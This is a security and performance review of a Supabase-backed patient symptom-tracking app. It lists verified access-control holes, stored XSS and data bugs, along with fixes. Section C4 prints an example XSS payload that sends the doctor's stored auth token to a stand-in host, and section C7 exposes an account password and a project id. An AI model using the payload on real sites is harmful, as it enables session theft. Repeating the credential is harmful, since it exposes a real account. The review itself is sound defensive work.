# ArogyaTrack — Code Review, Bottlenecks & Improvements

_Reviewed: 2026-12-24 — `index.html`, `doctor.html`, `js/*.js`, `css/styles.css`, `supabase/schema.sql`, plus the **live** Supabase project (`tsuptvlmpaqhdbzemynl`: security + performance advisors, and RLS attack tests run inside a rolled-back transaction)._

---

## 1. Verdict

| Area | Rating | One-line summary |
| :--- | :---: | :--- |
| **The idea** | **4.5 / 5** | Solves a real gap (the 15 days between visits), bilingual, voice-first, doctor-time-aware, deliberately non-advisory. |
| **UX / product thinking** | 4 / 5 | 4-level taps, Telugu, hover-to-see-note chart, separate doctor portal are all excellent. |
| **Security (today)** | **1.5 / 5** | Three confirmed privilege-escalation holes + stored XSS. Fine for a demo with your mother, **not** safe for other people's health data yet. |
| **Scalability** | 2.5 / 5 | Works for 1–5 patients; silently breaks at ~1000 log rows and ~100 sign-ups. |
| **Code maintainability** | 3 / 5 | Readable, but string-template rendering with no escaping and global state will not age well. |

**Why the idea is 4.5 and not 5:** the concept is a clear 5, but a 5 needs proof that a real doctor changes a decision because of the graph, and that your mother keeps logging past day 10. Neither can be known until the trial. Retention (daily logging fatigue) is the single biggest risk to the idea, not the technology.

> [!IMPORTANT]
> **Do not give the link to anyone other than your mother and the doctor until Section 2 (Critical) is fixed.** Everything in Section 2 was verified, not guessed.

---

## 2. CRITICAL — fix before any real patient data

### C1. A patient can make themselves a doctor (VERIFIED)
`profiles_update_own` lets a user update **any column** of their own row, including `role`.
Test result (rolled back): a patient ran `update profiles set role='doctor'` → **succeeded**.
Impact: any patient could then link and read other patients' records via `link_patient_by_phone_or_code`.

**Fix** — make `role` immutable for end users:
```sql
-- Only allow users to change harmless columns
revoke update on public.profiles from authenticated;
grant  update (full_name, phone, preferred_lang) on public.profiles to authenticated;
-- profiles are created by the signup trigger only
drop policy if exists profiles_insert_own on public.profiles;
```

### C2. A patient can forge / unlock the "factual" summary (VERIFIED)
`visits_all_policy` is `FOR ALL` for patients. Test: patient set `summary_en='FORGED', summary_locked=false` → **1 row updated**. This defeats the whole "frozen, factual summary" promise, and a patient can also edit `status`, `doctor_advice`, `reports_discussed`, delete visits, etc.

**Fix** — split policies and lock server-owned columns:
```sql
drop policy visits_all_policy on public.visits;
create policy visits_select on public.visits for select to authenticated
  using ((select private.can_access_patient(patient_id)));
create policy visits_insert on public.visits for insert to authenticated
  with check ((select private.can_access_patient(patient_id)));
create policy visits_update on public.visits for update to authenticated
  using ((select private.can_access_patient(patient_id)))
  with check ((select private.can_access_patient(patient_id)));
-- no DELETE policy => nobody deletes clinical history from the client

revoke update on public.visits from authenticated;
grant  update (purpose, doctor_advice, reports_discussed, vitals,
               advised_followup_days, expected_next_visit_date) on public.visits to authenticated;
-- summary_en / summary_te / summary_locked / status => only the Edge Function (service_role) or triggers
```

### C3. A patient can assign any doctor to themselves (VERIFIED)
`patients_update_policy` allows changing `doctor_id` and `patient_code`. Test: **1 row updated.**

**Fix:**
```sql
revoke update on public.patients from authenticated;
grant  update (name, name_te, age, aadhaar_last4, phone, primary_concern, blood_group,
               height_cm, allergies, existing_conditions, preferred_lang, updated_at)
  on public.patients to authenticated;
-- doctor_id, user_id, patient_code are changed only via SECURITY DEFINER RPCs
```

### C4. Stored XSS: a patient can run script inside the doctor's browser
Every renderer builds HTML with template strings and **no escaping** (`patient.js`, `doctor.js`): patient name, note text (`log.english`), medicine name/purpose, visit purpose/advice, profile fields, and even the draft inside `<textarea>${draftNote}</textarea>`.
A note like `<img src=x onerror="fetch('https://evil/?t='+localStorage['arogyatrack-doctor-auth'])">` would execute **in the doctor's session** and steal the doctor's token (stored in `localStorage`) → read every linked patient.

**Fix:**
```js
// js/utils.js
const ESC = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };
const esc = (v) => String(v ?? "").replace(/[&<>"']/g, (c) => ESC[c]);
```
Wrap **every** interpolated value: `${esc(log.english)}`, `${esc(patient.name)}` … Also:
- Add a CSP `<meta http-equiv="Content-Security-Policy">` (script-src limited to self + the 3 CDNs + Supabase).
- Move auth storage off `localStorage` only if you later add a server (not required now; escaping + CSP is the real fix).

### C5. Anyone can register any phone number (no ownership proof)
Sign-up uses a synthetic email `arogyatrack.<phone>@gmail.com` + password. There is **no OTP**, so:
- Someone can create the account for your mother's number first (account squatting), then the doctor links the wrong person by phone.
- Those are **real Gmail addresses owned by strangers**; if "Confirm email" or password-reset is ever turned on, health-app emails go to them.

**Fix (pick one):**
1. Supabase **Phone Auth + OTP** (needs an SMS provider; in India this needs DLT registration → cost/time).
2. Cheapest for the trial: doctor **creates** the patient account in clinic (patient never self-registers), or use an email domain you own (`@arogyatrack.in`) and keep sign-up closed. At minimum, enable **CAPTCHA** (Cloudflare Turnstile, free) and **rate limits** on sign-up.

### C6. `link_patient_by_phone_or_code` is too powerful
- Matches on `patients.phone`, which the patient can edit freely → can be pointed at someone else's number, and `limit 1` picks an arbitrary row on duplicates.
- Any doctor can **overwrite another doctor's** `doctor_id` (silent patient theft).
- No patient consent, no audit trail.
- Supabase advisor: executable by `anon` (it errors for anon today, but remove the surface).

**Fix:**
```sql
revoke execute on function public.link_patient_by_phone_or_code(text) from public, anon;
-- match ONLY on patient_code; refuse if doctor_id is already set to someone else;
-- write a row to an access_log table (who, patient, when).
```
Better long-term: patient shows a **6-digit share code** from their profile; doctor types it (consent by design).

### C7. Weak credentials in use
The doctor account password is the phone number (`7981133014`), shared in chat. Change it. Also turn on **Leaked Password Protection** (advisor warning) and raise min length to 8.

---

## 3. HIGH — data-loss / silent-failure bugs

### H1. Logs silently truncated at 1000 rows
`sbLoadLivePatients()` fetches `daily_logs … in('patient_id', ids)` with no limit. PostgREST caps responses at **1000 rows** by default → once the doctor's patients have >1000 logs in total (≈3 patients × 1 year), the **newest** logs (ordered ascending) vanish from the graph with **no error**.
**Fix:** load only the *selected patient* + *selected visit* (`.eq('visit_id', id)`), select explicit columns, paginate with `.range()`.

### H2. Sign-up will start failing around ~100 patients
`handle_new_user()` generates `'OP-' || random 1000–9999` and `patient_code` is `UNIQUE`. Only 9000 values → birthday collisions begin near **~100 users**, and the trigger raises → **"Database error saving new user"**, with a half-created auth user.
**Fix:**
```sql
create sequence public.patient_code_seq start 1001;
-- default: 'OP-' || to_char(now(),'YYYY') || '-' || lpad(nextval('public.patient_code_seq')::text, 5, '0')
```

### H3. Check-in date uses UTC, not IST → overwrites yesterday
`new Date().toISOString().slice(0,10)` is a **UTC** date. A check-in made between **00:00 and 05:30 IST** is saved on *yesterday's* date and **overwrites yesterday's log** via the upsert. Medicine day counting (`start_date` defaults to DB `current_date` = UTC) has the same off-by-one.
**Fix:**
```js
const localDate = (d = new Date()) =>
  new Date(d.getTime() - d.getTimezoneOffset() * 60000).toISOString().slice(0, 10);
```
and set DB defaults with `(now() at time zone 'Asia/Kolkata')::date`.

### H4. The UI fabricates ratings the patient never gave
`draftSymptoms` is pre-filled (`legPain:1, hotFlashes:1, sleep:2, energy:2`). Tapping **Save** without touching anything stores *"Mild leg pain, Mild hot flashes, Good sleep"* as real data. Missing keys are also defaulted on read (`sleep ?? 2`).
This contradicts your own rule ("the app only reports what the patient said"), and the doctor's graph will show invented points.
**Fix:** start every symptom as `null` (no chip selected), save `null` for untouched ones, and render `null` as a **gap** in the chart. Reset `draftSymptoms` after save and on sign-out.

### H5. "Locked" summaries can lock *empty*
The trigger sets `summary_locked = true` the moment a new visit is inserted — but if the summary was never generated, it freezes as `NULL` forever.
**Fix:** generate the summary (Edge Function) **before** inserting the next visit, or let the function write to a locked visit exactly once (`summary_en is null`).

### H6. Chart hides gaps in logging
The x-axis is categorical and labels are `Day ${index+1}` (n-th *logged* day). If your mother logs on days 1, 2 and 6, the chart shows "Day 1, 2, 3" — the doctor can't see she was silent for 3 days, which is itself clinically useful.
**Fix:** Chart.js **time scale** (`type: 'time'`, `spanGaps: false`) and label by real date.

### H7. Free-tier operational risks (important for health data)
- **Supabase free projects pause after ~7 days of inactivity** → the app goes down mid-trial. (You already had to pause one project to fit the 2-project limit.)
- **No automatic backups** on the free plan. Schedule a weekly `pg_dump` / CSV export of `patients, visits, medicines, daily_logs` until you move to Pro.

---

## 4. MEDIUM — performance bottlenecks

| # | Finding | Where | Fix |
| :-: | :--- | :--- | :--- |
| P1 | `refreshLiveData()` after **every** save re-fetches session + profile + **all** patients + visits + medicines + logs, then re-renders the whole app | `app.js`, `doctorApp.js` | After a write, update local state (or refetch only that patient's visit). Doctor portal: lazy-load per selected patient. |
| P2 | `select("*")` everywhere (includes unused JSONB / text) | `supabaseClient.js` | Select only used columns. |
| P3 | `renderApp()` rebuilds the DOM on every chip tap → textarea loses focus/caret; Chart.js destroyed/recreated on every doctor interaction | `patient.js`, `doctor.js` | Update only the changed chip; keep the chart instance and call `chart.data = …; chart.update()`. |
| P4 | `mapDbPatientToUi` filters the full arrays inside nested loops (O(patients × visits × logs)) | `supabaseClient.js` | Group once with a `Map` keyed by `visit_id`. |
| P5 | Unpinned CDN scripts: `lucide@latest`, `supabase-js@2`; no SRI | `index.html`, `doctor.html` | Pin exact versions + `integrity` hashes (a compromised CDN script runs with the doctor's token). Better: bundle locally. |
| P6 | `chart.js` (~200 KB) loaded on the **patient** page that never draws a chart; `mockData.js` loaded on the doctor page that never uses it | `index.html`, `doctor.html` | Remove the unused `<script>` tags. |
| P7 | Advisor: unindexed FK `visits.created_by`; unused/redundant index `visits_patient_id_idx` (covered by `visits_patient_date_idx`) | DB | `create index on visits(created_by)`; `drop index visits_patient_id_idx`. |
| P8 | Doctor must refresh to see new check-ins | `doctorApp.js` | Supabase Realtime on `daily_logs` (free) or a 60 s poll of the selected patient. |

---

## 5. MEDIUM — product / correctness gaps

1. **Signed-out visitors see demo patients** (`Lakshmi Devi`, `Padma Kumari`) — fake health data served to the public. Show a clean sign-in screen and delete `mockData.js` from production.
2. **Mixed-language UI:** many strings in `patient.js` are hard-coded English (*Add Medicine, Edit Profile, Save Visit, form labels, doctor table headers*). A Telugu-only user hits English forms. Move all into `translations.js`.
3. **Voice input is browser-dependent:** Web Speech `te-IN` works in Chrome (Android/desktop), not Firefox/Safari, and **audio is sent to Google/Microsoft**. Show a short consent line, test on your mother's actual phone, and always keep typing as a fallback. It also doesn't restart if the language is toggled mid-recording.
4. **Patient language toggle only changes UI**, not the stored `original_lang` correctness — if she toggles to EN but speaks Telugu, it's saved as `en`. Detect script (`/[\u0C00-\u0C7F]/`) instead of trusting the toggle.
5. **Translation not wired yet:** `english_text` is a copy of `original_text`, so the doctor currently reads **Telugu** in the "English" column. This is the first thing the doctor will notice.
6. **Medicine "course day" is calendar-based**, not adherence-based; label it clearly ("Day 3 of 5 since start") so nobody reads it as "took 3 doses".
7. **PWA install:** `manifest.json` has only an SVG icon. Android/Chrome install prompts need **192×192 and 512×512 PNG** icons, and iOS needs a **180×180 PNG** `apple-touch-icon`. No service worker = no offline; add a minimal one (cache shell) so a flaky connection doesn't show a blank page.
8. **No account/data deletion or consent record** — required in practice under India's **DPDP Act 2023** for health data. Add: consent checkbox at sign-up (store timestamp), "Delete my data", privacy policy page, and note that voice/AI text is sent to Google when Gemini is added.
9. **Access logging:** nothing records which doctor viewed/linked which patient. Add a small `access_log` table.
10. **Raw DB errors shown to users** (`err.message` in toasts). Map known codes to friendly text and log the rest.
11. **No `onAuthStateChange`** listener → token-refresh failures or sign-out in another tab aren't reflected. Add `sb.auth.onAuthStateChange(() => refreshLiveData())`.
12. **One doctor per patient** (`patients.doctor_id`). Fine now; when a second doctor/clinic arrives, replace with a `doctor_patients` join table.

---

## 6. LOW — maintainability

- `patient.js` is ~880 lines of HTML-in-strings with global mutable flags (`isAddingMedicine`, `isEditingProfile`, `isAddingVisit`). Split into `views/*.js` and keep UI state in one object.
- Duplicated code: `showToast`, `getActivePatients` (in `app.js` and `doctorApp.js`), profile-strip markup (patient + doctor).
- `schema.sql` is **out of sync** with the live DB (missing: `link_patient_by_phone_or_code`, `handle_new_user` trigger, `profiles.phone`, `profiles_insert_own`, the `private` schema grants). Keep schema as migrations (`supabase/migrations/*.sql`) so a fresh project can be rebuilt in one command.
- No tests / linter. Add ESLint + a few Playwright flows (sign-up → check-in → doctor sees it) and **RLS tests** (the three attacks above should become permanent regression tests).
- Accessibility: severity is conveyed mostly by colour; add icons/text (already partly text — good), ensure tap targets ≥ 44 px on phones and test with larger font sizes for older users.

---

## 7. Suggested order of work

```mermaid
flowchart LR
    A["1. Lock RLS<br/>(C1, C2, C3, C6)"] --> B["2. Escape HTML + CSP<br/>(C4, P5)"]
    B --> C["3. Fix data bugs<br/>(H2, H3, H4, H6)"]
    C --> D["4. Per-patient loading<br/>(H1, P1, P2)"]
    D --> E["5. Gemini Edge Functions<br/>(translate + summarize, H5)"]
    E --> F["6. Sign-up hardening<br/>(C5, C7, CAPTCHA, consent)"]
    F --> G["7. Backups, PWA icons,<br/>realtime, Telugu strings"]
```

**Minimum bar before showing the doctor:** steps 1–3 (about half a day). **Minimum bar before any other patient uses it:** steps 1–6.

---

## 8. What is genuinely good (keep it)

- Separate patient and doctor portals with separate session keys.
- RLS enabled on every table; `can_access_patient` wrapped in `(select …)` for performance; FK indexes added; masked Aadhaar only.
- 0–3 elder-friendly scale, JSONB symptoms (new symptoms need no migration), 1-log-per-day constraint.
- Non-advisory design: the app reports, the doctor decides.
- Hover-on-graph shows the patient's own words — a strong doctor-facing feature.
